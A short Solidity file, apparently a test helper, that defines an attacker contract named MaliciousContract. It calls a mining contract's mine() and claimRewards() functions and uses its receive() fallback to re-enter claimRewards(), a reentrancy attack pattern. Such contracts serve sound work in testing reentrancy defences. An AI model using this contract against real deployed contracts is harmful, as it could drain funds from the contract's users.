// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

contract MaliciousContract {
    address public miningContract;

    constructor(address _miningContract) {
        require(_miningContract != address(0), "Invalid mining contract address");
        miningContract = _miningContract;
    }

    function attack(uint256 amount, uint256 deadline, uint8 v, bytes32 r, bytes32 s) external {
        (bool success,) = miningContract.call(
            abi.encodeWithSignature("mine(uint256,uint256,uint8,bytes32,bytes32)", amount, deadline, v, r, s)
        );
        require(success, "Initial mine failed");
        // Attempt reentrancy
        (bool success2,) = miningContract.call(abi.encodeWithSignature("claimRewards()"));
        require(success2, "Reentrancy failed");
    }

    // Fallback to attempt reentrancy
    receive() external payable {
        (bool success,) = miningContract.call(abi.encodeWithSignature("claimRewards()"));
        require(success, "Reentrancy failed");
    }
}